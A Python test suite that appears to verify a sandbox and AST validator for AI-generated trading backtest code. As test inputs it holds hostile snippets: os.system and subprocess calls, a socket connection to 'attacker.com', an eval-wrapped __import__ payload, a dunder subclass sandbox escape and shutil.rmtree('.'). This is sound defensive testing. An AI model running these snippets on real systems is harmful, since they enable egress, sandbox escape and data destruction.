"""
AlphaAgent Security & Sandboxing Verification Test Suite.
Validates the Zero-Trust Defense-in-Depth layer against adversarial payloads:
1. OS Command Injection
2. Socket Network Egress
3. Subprocess Spawning
4. Dynamic eval/exec Obfuscation
5. Dunder Sandbox Escape
6. Legitimate Backtest Code Execution
7. Executor Integration & Error Handling
"""

import os
import sys
import tempfile
from concurrent.futures import ThreadPoolExecutor
from unittest.mock import patch

# Ensure root in path
sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))

from src.tools.security import validate_code_safety
from src.tools.executor import execute_backtest_code

def test_os_injection_blocked():
    print("[TEST 1/7] Testing OS command injection interception...")
    malicious_code = """
import os
os.system("echo HACKED > hacked.txt")
"""
    result = validate_code_safety(malicious_code)
    assert not result["is_safe"], "Failed: Malicious OS import was not rejected!"
    assert any("os" in v for v in result["violations"]), "Failed: Expected 'os' violation in report."
    print("  -> Passed! Blocked 'import os' and 'os.system()' via AST analysis.")

def test_socket_network_egress_blocked():
    print("[TEST 2/7] Testing socket network egress interception...")
    malicious_code = """
import socket
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("attacker.com", 4444))
"""
    result = validate_code_safety(malicious_code)
    assert not result["is_safe"], "Failed: Socket network egress was not rejected!"
    assert any("socket" in v for v in result["violations"]), "Failed: Expected 'socket' violation."
    print("  -> Passed! Blocked 'import socket' via AST analysis.")

def test_subprocess_spawning_blocked():
    print("[TEST 3/7] Testing subprocess spawning interception...")
    malicious_code = """
import subprocess
subprocess.run(["cmd.exe", "/c", "dir"])
"""
    result = validate_code_safety(malicious_code)
    assert not result["is_safe"], "Failed: Subprocess import was not rejected!"
    assert any("subprocess" in v for v in result["violations"]), "Failed: Expected 'subprocess' violation."
    print("  -> Passed! Blocked 'import subprocess' via AST analysis.")

def test_dynamic_eval_blocked():
    print("[TEST 4/7] Testing dynamic eval/exec obfuscation interception...")
    malicious_code = """
payload = "__import__('os').system('dir')"
eval(payload)
"""
    result = validate_code_safety(malicious_code)
    assert not result["is_safe"], "Failed: eval() call was not rejected!"
    assert any("eval" in v for v in result["violations"]), "Failed: Expected 'eval()' violation."
    print("  -> Passed! Blocked 'eval()' dynamic execution primitive via AST analysis.")

def test_dunder_escape_blocked():
    print("[TEST 5/7] Testing Python dunder reflection escape interception...")
    malicious_code = """
classes = ().__class__.__bases__[0].__subclasses__()
"""
    result = validate_code_safety(malicious_code)
    assert not result["is_safe"], "Failed: Dunder attribute escape was not rejected!"
    assert any("__subclasses__" in v or "__bases__" in v for v in result["violations"]), "Failed: Expected dunder violation."
    print("  -> Passed! Blocked '__subclasses__' and '__bases__' reflection attributes.")

def test_legitimate_code_allowed():
    print("[TEST 6/7] Testing legitimate quantitative backtesting code allowance...")
    legitimate_code = """
import pandas as pd
import numpy as np
import matplotlib.pyplot as plt

data = {'Price': [100, 102, 101, 105, 108]}
df = pd.DataFrame(data)
df['Return'] = df['Price'].pct_change()
mean_ret = float(df['Return'].mean())
"""
    result = validate_code_safety(legitimate_code)
    assert result["is_safe"], f"Failed: Legitimate code was falsely flagged! Violations: {result['violations']}"
    print("  -> Passed! Legitimate pandas/numpy/matplotlib code passed AST security validation.")

def test_executor_sandbox_integration():
    print("[TEST 7/7] Testing executor defense-in-depth pre-flight rejection...")
    malicious_code = "import shutil; shutil.rmtree('.')"
    exec_result = execute_backtest_code(malicious_code)
    assert not exec_result["success"], "Failed: Executor should have failed on malicious code!"
    assert exec_result["execution_mode"] == "ast_rejected", f"Failed: Expected 'ast_rejected' mode, got: {exec_result['execution_mode']}"
    assert "SecurityViolation" in exec_result["error"], "Failed: Expected SecurityViolation error message."
    print("  -> Passed! Executor safely rejected malicious code before file creation or process execution.")

def test_concurrent_execution_isolation():
    print("[TEST 8/8] Testing concurrent per-run directory isolation...")
    template = """
import json
import time
import matplotlib.pyplot as plt

time.sleep(0.15)
plt.figure(figsize=(4, 2))
plt.plot([1, 2, 3], [10, 12, 15])
plt.savefig("outputs/equity_curve.png")
plt.close()

print("===METRICS_JSON_START===")
print(json.dumps({{"ticker": "{ticker}", "sharpe_ratio": 1.35}}))
print("===METRICS_JSON_END===")
"""
    with tempfile.TemporaryDirectory() as tmpdir:
        with ThreadPoolExecutor(max_workers=2) as pool:
            f1 = pool.submit(execute_backtest_code, template.format(ticker="NVDA"), output_dir=tmpdir, prefer_docker=False)
            f2 = pool.submit(execute_backtest_code, template.format(ticker="AAPL"), output_dir=tmpdir, prefer_docker=False)
            res1 = f1.result()
            res2 = f2.result()

        assert res1["success"] is True, f"Run 1 failed: {res1.get('error')}"
        assert res2["success"] is True, f"Run 2 failed: {res2.get('error')}"
        assert res1["run_id"] != res2["run_id"], "Concurrent runs must receive unique run IDs"
        assert res1["run_dir"] != res2["run_dir"], "Concurrent runs must use separate run directories"
        assert res1["metrics"]["ticker"] == "NVDA"
        assert res2["metrics"]["ticker"] == "AAPL"
        assert res1["chart_path"] != res2["chart_path"]
        assert os.path.exists(res1["chart_path"])
        assert os.path.exists(res2["chart_path"])
    print("  -> Passed! Concurrent executions isolated with zero script/chart collisions.")


def test_fail_closed_when_docker_required_and_unavailable():
    print("[TEST 9/10] Testing fail-closed policy when Docker is unavailable...")
    safe_code = "print('should not run on host')"
    with patch.dict(os.environ, {"ALPHA_REQUIRE_DOCKER_SANDBOX": "1", "DISABLE_DOCKER_SANDBOX": "1"}):
        res = execute_backtest_code(safe_code)
    assert res["success"] is False
    assert res["execution_mode"] == "docker_required_unavailable"
    assert "ExecutionDeniedError" in res["error"]

    with patch.dict(os.environ, {"ALPHA_ENV": "production", "DISABLE_DOCKER_SANDBOX": "1"}):
        res_prod = execute_backtest_code(safe_code)
    assert res_prod["success"] is False
    assert res_prod["execution_mode"] == "docker_required_unavailable"
    print("  -> Passed! Host subprocess fallback blocked under production fail-closed policy.")


def test_fail_closed_blocks_docker_runtime_fallback():
    print("[TEST 10/10] Testing fail-closed policy when Docker runtime crashes...")
    import src.tools.executor as exec_mod

    safe_code = "print('should not fall back on docker crash')"
    with tempfile.TemporaryDirectory() as tmpdir:
        with patch.object(exec_mod, "is_docker_available", return_value=True), \
             patch.object(exec_mod, "is_sandbox_image_ready", return_value=True), \
             patch.object(exec_mod.subprocess, "run", side_effect=OSError("Docker daemon crashed")):
            res = exec_mod.execute_backtest_code(
                safe_code,
                output_dir=tmpdir,
                prefer_docker=True,
                require_docker=True,
            )
    assert res["success"] is False
    assert res["execution_mode"] == "docker_required_unavailable"
    assert "ExecutionDeniedError" in res["error"]
    print("  -> Passed! Docker runtime crash failed closed without falling back to host subprocess.")


if __name__ == "__main__":
    print("==================================================")
    print("RUNNING ALPHA-AGENT ZERO-TRUST SECURITY TEST SUITE")
    print("==================================================\n")
    test_os_injection_blocked()
    test_socket_network_egress_blocked()
    test_subprocess_spawning_blocked()
    test_dynamic_eval_blocked()
    test_dunder_escape_blocked()
    test_legitimate_code_allowed()
    test_executor_sandbox_integration()
    test_concurrent_execution_isolation()
    test_fail_closed_when_docker_required_and_unavailable()
    test_fail_closed_blocks_docker_runtime_fallback()
    print("\n==================================================")
    print("ALL 10 ZERO-TRUST SECURITY TESTS PASSED (10/10)!")
    print("==================================================")
